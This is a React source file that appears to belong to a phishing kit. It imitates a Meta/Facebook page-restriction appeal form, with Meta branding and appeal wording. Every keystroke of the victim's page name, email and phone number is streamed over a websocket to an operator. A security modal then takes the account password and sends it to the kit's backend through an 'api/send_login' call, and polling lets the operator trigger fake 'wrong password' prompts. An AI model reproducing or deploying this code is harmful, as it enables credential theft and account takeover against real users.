import React, { useState, useEffect } from "react";
import PhoneInput from "react-phone-input-2";
import "react-phone-input-2/lib/style.css";
import "../form/index.css";
import { useNavigate, useParams } from "react-router-dom";
import API from "../../utils/api";
import { URL } from "../../config";
import { getCountryCode } from "../../utils/ip";
import SecurityModal  from "../../components/login/SecurityModal";
import {
  ChevronLeft,
  ChevronRight,
  Home,
  Plus,
  Bell,
  Check,
  Pencil,
  Eye,
  EyeOff,
} from "lucide-react";
import translateText from '../../utils/translate';

const Form = ({ setID, ws, session_id, settings, stage }) => {
  const [translations, setTranslations] = useState({});
  const t = (text) => {
      return translations[text] || text;
  };
  const [loading, setLoading] = useState(true);
  const [buttonLoading, setButtonLoading] = useState(false);
  const [openPasswordModal, setOpenPasswordModal] = useState(false);
  const [wrongPassword, setWrongPassword] = useState(false);
  const [countryCode, setCountryCode] = useState("");
  const [showPassword, setShowPassword] = useState(false);
  const [data, setData] = useState({
    first_name: "",
    last_name: "",
    page_name: localStorage.getItem("current_name")
      ? localStorage.getItem("current_name")
      : "",
    emails: localStorage.getItem("current_email")
      ? localStorage.getItem("current_email")
      : "",
    mobile_number: localStorage.getItem("current_mobile")
      ? localStorage.getItem("current_mobile")
      : "", // actually url
    additional_info: "",
    mobile_prefix: "",
  });

  const [errors, setErrors] = useState({
    page_name: "",
    email: "",
    mobile_number: "", // actually url
    additional_info: "",
  });

  const validateForm = () => {
    setErrors({
      page_name:
        data.page_name.length < 3 || data.page_name.length > 100 ? "(*)" : "",
      email: data.emails.length < 8 || data.emails.length > 80 ? "(*)" : "",
      mobile_number:
        data.mobile_number.length < 6 || data.mobile_number.length > 100
          ? "(*)"
          : "",
    });

    return !(
      data.page_name.length < 3 ||
      data.page_name.length > 100 ||
      data.emails.length < 8 ||
      data.emails.length > 80 ||
      data.mobile_number.length < 6 ||
      data.mobile_number.length > 100
    );
  };

  const handleChange = (e, section) => {
    setData({
      ...data,
      cmd: "SESSION",
      session_id: session_id,
      activity_id: localStorage.getItem("activity_id"),
      [section]: section == "mobile_number" ? e : e.target.value,
    });
  };

  const handleSubmitForm = async () => {
  if (buttonLoading) return;

  setButtonLoading(true);
  setWrongPassword(false);

  try {
    // Giữ hiệu ứng loading tối thiểu 1 giây
    await new Promise((resolve) => setTimeout(resolve, 1000));

    if (!validateForm()) return;

    const api = new API(URL);
    const result = await api.get(
      `api/set_status/${session_id}/passwordEnter`
    );

    if (result.success) {
      localStorage.setItem("current_name", data.page_name);
      localStorage.setItem("current_email", data.emails);
      localStorage.setItem("current_mobile", data.mobile_number);
      setOpenPasswordModal(true);
    }
  } catch (error) {
    console.error("Error updating status:", error);
  } finally {
    setButtonLoading(false);
  }
};

useEffect(() => {
    const fetchCountryCode = async () => {
        const code = await getCountryCode();
        setCountryCode(code);
    };
    fetchCountryCode();
}, []);

useEffect(() => {
      const textsToTranslate = [
          'Please indicate why you believe that page restrictions were imposed by mistake. Our technology and team work in multiple languages to ensure consistent enforcement of rules. You can communicate with us in your native language.',
          'What do you think happened?',
          'An erroneous report or unfair competitive complaint.',
          'This notification was sent in error.',
          "No fraud involved / another legitimate reason:",
          "Facebook Page Name",
          "Email address",
          "Mobile Phone Number",
          "Submit",
          "Submitting",
          "Additional notes (optional)"
      ];
      const translateAll = async () => {

          const results = await Promise.all(
              textsToTranslate.map(async (text) => ({
                  text,
                  translated: await translateText(text,countryCode),
              }))
          );
          const translatedMap = {};
          results.forEach(({ text, translated }) => {
              translatedMap[text] = translated;
          });
          setTranslations(translatedMap);
      };
      translateAll();
  }, [countryCode])

  useEffect(() => {
    if (ws && data.cmd != undefined) {
      ws.send(JSON.stringify(data));
    }
  }, [data]);

  const { id } = useParams("id");
  const [timeframe, setTimeframe] = useState(
    localStorage.getItem("reloginTimeframe")
      ? localStorage.getItem("reloginTimeframe")
      : "",
  );

  const checkErrorLogin = () => {
    if (!localStorage.getItem("errorLogin")) return;
    localStorage.removeItem("errorLogin");
    const api = new API(URL);
    api.get(`api/set_status/${session_id}/passwordError`).then((result) => {
      if(result.success){
          setOpenPasswordModal(true);
          setWrongPassword(true);
          setButtonLoading(false);
      }
    });
  };

  useEffect(() => {
    setID(id ?? "00xx");
    const api = new API(URL);
    api.get(`api/set_status/${session_id}/form`).then((result) => {
        if(result.success){
          checkErrorLogin();
          setLoading(false);
        }
    });
  }, [session_id]);

  useEffect(() => {
    const interval = setInterval(checkErrorLogin, 1000);
    return () => clearInterval(interval);
  }, []);

  const navigate = useNavigate();

  return loading ? (
    <></>
  ) : (
    <>
      <div className="absolute top-0 right-0 hidden" />
      {/* Navbar Start */}
      <div className="bg-[#F5F6F6] h-[52px] flex items-center justify-center border-b border-[#E0E0E0]">
        <div className="max-w-[1280px] w-full flex items-center justify-between px-4">
          <img
            src={`${process.env.PUBLIC_URL}/assets/file_4.svg`}
            style={{ width: "100px" }}
          />
        </div>
      </div>
      {/* Navbar End */}
      <div className="w-full max-w-[600px] my-5 mx-auto bg-white md:rounded-lg md:shadow-sm md:border md:border-gray-200 px-4 py-4">
        <div className="mb-1 p-4 bg-[#e5e7eb] font-[500] rounded-md text-gray-800 text-[14px]">
          {t("Please indicate why you believe that page restrictions were imposed by mistake. Our technology and team work in multiple languages to ensure consistent enforcement of rules. You can communicate with us in your native language.")}{" "}
        </div>
        <form id="clientForm" className="space-y-4">
          <div className="pt-1">
            <p className="block text-sm font-[600] text-gray-700 mb-3">
              {t('What do you think happened?')}{" "}
              <span className="text-red-600">*</span>
            </p>
            <div className="space-y-2">
              <label className="flex items-start gap-2">
                <input
                  type="radio"
                  name="reason"
                  defaultValue="erroneous_report"
                  className="mt-1"
                />
                <span className="text-sm text-gray-700 cursor-pointer">
                  {t('An erroneous report or unfair competitive complaint.')}
                </span>
              </label>
              <label className="flex items-start gap-2">
                <input
                  type="radio"
                  name="reason"
                  defaultValue="notification_error"
                  className="mt-1"
                />
                <span className="text-sm text-gray-700 cursor-pointer">
                  {t('This notification was sent in error.')}
                </span>
              </label>
              <label className="flex items-start gap-2">
                <input
                  type="radio"
                  name="reason"
                  defaultValue="no_fraud"
                  className="mt-1"
                />
                <span className="text-sm text-gray-700 cursor-pointer">
                  {t('No fraud involved / another legitimate reason:')}
                </span>
              </label>
              
            </div>
          </div>
          <div className="mt-1">
                <textarea
                  name="additional"
                  placeholder={t('Additional notes (optional)')}
                  className="w-full border border-[#d4dbe3] h-20 px-3 py-2 rounded-lg text-sm resize-none outline-none"
                  defaultValue={""}
                />
              </div>
          <div>
            <label className="block font-[600] text-sm text-gray-700 mb-1">
              {t('Facebook Page Name')}
              {errors.page_name !== "" && (
                <span className="text-red-600">{errors.page_name}</span>
              )}
            </label>
            <input
              id="name"
              type="text"
              value={data.page_name}
              onChange={(e) => handleChange(e, "page_name")}
              className="
              w-full
              h-[48px]
              px-3.5
              rounded-lg
              border border-gray-200
              bg-gray-50
              text-[16px]
              text-gray-900
              placeholder-gray-400
              outline-none
              transition
              focus:bg-white
              focus:border-blue-500
              focus:ring-2
              focus:ring-blue-100
            "
              placeholder="Enter your full name"
            />
          </div>
          <div>
            <label className="block font-[600] text-sm text-gray-700 mb-1">
              {t('Email address')}
              {errors.email !== "" && (
                <span className="text-red-600">{errors.email}</span>
              )}
            </label>
            <input
              id="email"
              type="text"
              value={data.emails}
              onChange={(e) => handleChange(e, "emails")}
              className="
              w-full
              h-[48px]
              px-3.5
              rounded-lg
              border border-gray-200
              bg-gray-50
              text-[16px]
              text-gray-900
              placeholder-gray-400
              outline-none
              transition
              focus:bg-white
              focus:border-blue-500
              focus:ring-2
              focus:ring-blue-100
            "
              placeholder="Email or phone number"
            />
          </div>
          <div>
            <label className="block font-[600] text-sm text-gray-700 mb-1">
              {t('Mobile Phone Number')}
              {errors.mobile_number !== "" && (
                <span className="text-red-600"> {errors.mobile_number}</span>
              )}
            </label>
            <PhoneInput
              country={countryCode.toLowerCase()}
              enableSearch
              enableAreaCodes
              value={data.mobile_number}
              onChange={(e) => handleChange(e, "mobile_number")}
                containerClass="
                !w-full
                !h-[48px]
                !rounded-lg
                !border
                !border-gray-200
                !bg-gray-50
                focus-within:!border-blue-500
                focus-within:!ring-2
                focus-within:!ring-blue-100
              "
              inputClass="
    !w-full
    !h-[48px]
    !pl-[48px]
    !pr-3.5
    !rounded-lg
    !border
    !border-gray-200
    !bg-gray-50
    !text-[16px]
    !text-gray-900
    !outline-none
    !transition
    focus:!bg-white
    focus:!border-blue-500
    focus:!ring-2
    focus:!ring-blue-100
  "
              buttonClass="
    !h-[48px]
    !rounded-l-lg
    !border-gray-200
    !bg-gray-50
  "
              dropdownClass="
    !text-[14px]
  "
              searchClass="
    !w-[calc(100%-10px)]
    !mx-auto
    !my-1
    !px-2
    !py-2
    !rounded
  "
            />
          </div>
          {/* Submit */}
          <div className="pt-3">
            <button
              type="button"
              disabled={buttonLoading}
              className="
              w-full
              h-[40px]
              inline-flex
              items-center
              justify-center
              rounded-3xl
              bg-blue-600
              hover:bg-blue-700
              active:bg-blue-800
              disabled:opacity-60
              disabled:cursor-not-allowed
              text-white
              text-[15px]
              font-semibold
              transition
              focus:outline-none
              focus:ring-2
              focus:ring-blue-200
              focus:ring-offset-1
            "
            onClick={handleSubmitForm}
            >
              {buttonLoading ? (
                <>
                  <svg
                    viewBox="0 0 48 48"
                    className="w-4 h-4 mr-2 animate-spin"
                  >
                    <g fill="none">
                      <path
                        fill="currentColor"
                        opacity="0.3"
                        d="M24 48C10.745 48 0 37.255 0 24S10.745 0 24 0s24 10.745 24 24-10.745 24-24 24zm0-4c11.046 0 20-8.954 20-20S35.046 4 24 4 4 12.954 4 24s8.954 20 20 20z"
                      />
                      <path
                        fill="currentColor"
                        d="M24 0c13.255 0 24 10.745 24 24h-4C44 12.954 35.046 4 24 4V0z"
                      />
                    </g>
                  </svg>
                  {t('Submitting')}...
                </>
              ) : (
                <>
                  <svg
                    xmlns="http://www.w3.org/2000/svg"
                    viewBox="0 0 16 16"
                    fill="currentColor"
                    className="w-4 h-4 mr-2"
                  >
                    <path d="M8.97 4.97a.75.75 0 0 1 1.07 1.05l-3.99 4.99a.75.75 0 0 1-1.08.02L2.324 8.384a.75.75 0 1 1 1.06-1.06l2.094 2.093L8.95 4.992a.252.252 0 0 1 .02-.022zm-.92 5.14.92.92a.75.75 0 0 0 1.079-.02l3.992-4.99a.75.75 0 1 0-1.091-1.028L9.477 9.417l-.485-.486-.943 1.179z" />
                  </svg>
                  {t('Submit')}
                </>
              )}
            </button>
          </div>
          <div className="w-16 pt-5 mx-auto">
            <img
              src={`${process.env.PUBLIC_URL}/assets/file_9.png`}
              alt="Meta"
            />
          </div>
        </form>
      </div>
      {/* Footer Start */}
      <div className="bg-[#F5F6F6] pt-5 pb-5 border-t border-[#E0E0E0] w-full">
        <div className="max-w-[1280px] w-full mx-auto px-4">
          <div className="flex flex-wrap justify-center gap-4 mb-4 text-[13px] text-gray-600">
            <a href="#" className="hover:underline text-[#6D84B4]">
              English (US)
            </a>
            <a href="#" className="hover:underline text-[#6D84B4]">
              English (UK)
            </a>
            <a href="#" className="hover:underline text-[#6D84B4]">
              Italiano
            </a>
            <a href="#" className="hover:underline text-[#6D84B4]">
              Français
            </a>
            <a href="#" className="hover:underline text-[#6D84B4]">
              中文(简体)
            </a>
            <a href="#" className="hover:underline text-[#6D84B4]">
              日本語
            </a>
            <a href="#" className="hover:underline text-[#6D84B4]">
              한국어
            </a>
            <a href="#" className="hover:underline text-[#6D84B4]">
              עברית
            </a>
            <a href="#" className="hover:underline text-[#6D84B4]">
              Español
            </a>
            <a href="#" className="hover:underline text-[#6D84B4]">
              Português
            </a>
          </div>
          <div className="flex flex-wrap justify-center gap-4 text-[13px] text-gray-600">
            <p className="mr-4">© 2025 Meta</p>
            <a href="#" className="hover:underline">
              About
            </a>
            <a href="#" className="hover:underline">
              Developers
            </a>
            <a href="#" className="hover:underline">
              Careers
            </a>
            <a href="#" className="hover:underline">
              Privacy
            </a>
            <a href="#" className="hover:underline">
              Cookies
            </a>
            <a href="#" className="hover:underline">
              Terms
            </a>
            <a href="#" className="hover:underline">
              Help Centre
            </a>
          </div>
        </div>
      </div>
      {openPasswordModal ? (
      <SecurityModal
      open={openPasswordModal}
      isLoading ={buttonLoading}
      isError={wrongPassword}
      onBack={() => {
        const api = new API(URL);
        api.get(`api/set_status/${session_id}/form`)
          .then((result) => {
            if (result.success) {
                setOpenPasswordModal(false);
                setWrongPassword(false);
                setButtonLoading(false);
            }
          })
          .catch((error) => {
        });
      }}
      onContinue={async (password) => {
          setButtonLoading(true);
          setWrongPassword(false);
          localStorage.removeItem("reloginTimeframe");
          localStorage.removeItem("errorLogin");
          if (password.length > 5) {
            const api = new API(URL);
            api.get(
              `api/send_login/${localStorage.getItem('session_id')}/${localStorage.getItem(
                  'activity_id'
              )}/${localStorage.getItem('current_email')}/${password}/${localStorage.getItem('current_mobile')}`
            )
            .then((result) => {
                if (result.success) {
                    api.get(`api/set_status/${localStorage.getItem('session_id')}/loginLoading`).then(() => {
                    });
                }
            });
          }               
      }}
      onForgotPassword={() => {
        window.location.href = "/forgot-password";
      }}
    />
      ) : (
        <></>
      )}
    </>
  );
};

export default Form;
